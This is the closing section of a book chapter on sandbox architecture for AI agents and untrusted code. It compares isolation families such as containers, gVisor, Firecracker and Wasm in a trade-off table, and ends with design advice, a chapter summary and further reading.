**The lesson is three mistakes currently being re-enacted**: treating a tool or plugin `import`ed into the agent process as a bounded component; letting environment variables and process credentials supply the authorization while model-generated parameters decide the access target; assuming "this MCP Server is officially published, so it may have full authority." The conclusion the Applet paid for with twenty-one years and thousands of vulnerabilities is worth copying out by hand: **a boundary is never stronger than what it shares with the untrusted code.**

## Architecture Trade-offs and Selection Advice

Reduced to a single operational sentence: first fix the multi-tenancy relationship, then pick the family, and finally fill in configuration along the four dimensions.

| Family | Boundary strength (what an escape must breach) | Compatibility | Density / per-instance cost | Cold start | When to use | When not to use |
| --- | --- | --- | --- | --- | --- | --- |
| ① OS primitives (`bwrap`/`nsjail`/Seatbelt) | Weak: the host kernel is the TCB | Highest: runs wherever it can run on the machine | Highest; MB-scale | sub-millisecond to millisecond | running your own or semi-trusted code locally; guarding against accidents; taming desktop apps | directly executing customer-uploaded code; on a machine carrying production credentials |
| ② Containers (OCI / `runc`) | Weak (default configuration): same kernel | High, best ecosystem | High; tens of MB | tens to hundreds of milliseconds | environment consistency, CI/CD, internal service isolation | treating a container as a tenant boundary; putting production credentials and IMDS on the same host |
| ③ User-space kernel (gVisor) | Medium: Sentry must be breached | Medium, with semantic gaps | Medium | hundreds of milliseconds | multi-tenant containers without going to VMs; medium strength while keeping the container interface | depending on obscure `ioctl`s, kernel features, or full-featured GPUs |
| ④ MicroVM (Firecracker / Kata) | Strong: two independent exploits | Medium-high (needs guest-kernel cooperation) | Medium-low; the guest kernel adds hundreds of MB | official <125 ms; subject to image and scheduling | untrusted multi-tenancy, code interpreters, SaaS executing customer code | hundred-thousand-scale short instances on one machine; needing interpreter state shared in-process |
| ⑤ Language runtime (Wasm / V8 Isolate) | Medium: any runtime defect degrades it to the same process | Low: must compile to the target | Extremely high | microsecond to millisecond | plugin systems, edge functions, ultra-high-density short tasks | needing arbitrary shells, `fork`, native binaries, or full POSIX |

Four pieces of advice: **Never lean on any single layer** — the MicroVM provides the hardware boundary while the VMM itself is narrowed with seccomp and namespaces (Firecracker's jailer), a container runs inside the guest, and egress is arbitrated by a proxy outside the boundary (defense in depth is owned by chapter 2); **State compatibility requirements explicitly** — "must run arbitrary Docker images" is a strong declaration that decides the size of your TCB; **Configuration attitude cannot compensate for structure** — a container that merely adds cgroups and `no-new-privileges` is not a security boundary, while an instance importing only three WASI interfaces may be steadier than a bare allowlist of over a thousand syscalls; **Write the containment budget and the proof manifest at project kickoff** — the radius of failure you allow, and the events that must leave evidence; write only the former and the system is guaranteed to deliver nothing when the postmortem comes.

## Chapter Summary

- The semantic properties static analysis would decide are undecidable by Rice's theorem; the sandbox replaces the undecidable **prediction** problem with a decidable **authorization-matching** problem, decided at every resource reference point. AI-generated code turns these conclusions into an everyday cost: textual randomness defeats feature-based defenses, and agents give data a channel to modify control flow.
- The isolation spectrum is the book's coordinate system, and the core law is "more sharing → faster, denser, weaker"; boundary strength is a structural quantity equal to the set of artifacts that must be independently breached between sandbox and host.
- The authorization paradigm is shifting: POLP demands minimal privilege at this moment, while POLA demands **no authority that need not be passed**; the confused deputy (printer → MCP tool) is rooted in two subjects' authorizations being conflated, and the cure is making authorization a transferable, attenuable capability handle (Landlock / WASI / placeholder tokens).
- The sandbox has a two-dimensional mission: containment (forward-looking, probabilistic, regression-testable) and proof (recordable, replayable, verifiable, formalizable); strong isolation does not automatically produce evidence — it pushes observation points outside the boundary instead — and agent attribution requires the decision chain, not the process, as the unit of audit. Three laws of the evolution history: a single primitive is not a boundary; the process is the cheapest strong boundary but does not isolate microarchitectural state; what gets abandoned is always a boundary drawn in the wrong place.
- **Next chapter preview**: this chapter argued that a boundary must exist, but what objects to carve the boundary along, whom it must keep out, and what counts as a breach are methodology questions. Chapter 2 goes from classical threat models to the new threats of the AI-agent era (indirect prompt injection, poisoned MCP Servers, models probing on their own), and gives a method for layering the attack surface and modeling four core failure modes.

## Further Reading

- Rice, H. G. (1953). *Classes of Recursively Enumerable Sets and Their Decision Problems*, Trans. AMS 74(2), 358–366. The theorem's exact statement and the definition of "non-trivial" — to understand why security properties are necessarily undecidable.
- Saltzer, J. H. & Schroeder, M. D. (1975). *The Protection of Information in Computer Systems*, Proc. IEEE 63(9). Read the least privilege, complete mediation, and records of compromises sections closely.
- Hardy, N. (1988). *The Confused Deputy: (or why capabilities might have been invented)*, ACM SIGOPS Operating Systems Review 22(4), 36–38. Very short and worth reading sentence by sentence; the constructive example it gives is clearer than any modern paper.
- Miller, M. S.'s essays on capability security and POLA (*Use-Case Capabilities*, *The Ode to Capability*). For why ambient authority is a structural defect, and why revocation is harder in capability systems than in ACLs.
- Agache, A. et al. (2020). *Firecracker: Lightweight Virtualization for Serverless Applications*, NSDI. Read why the device model was deleted, why the VMM is locked in seccomp too, and the measurement conditions behind the official overhead numbers.
- The `namespaces(7)` man page and the Security section of the bubblewrap repository README: the authoritative source for section 1.6's system-call sequence.
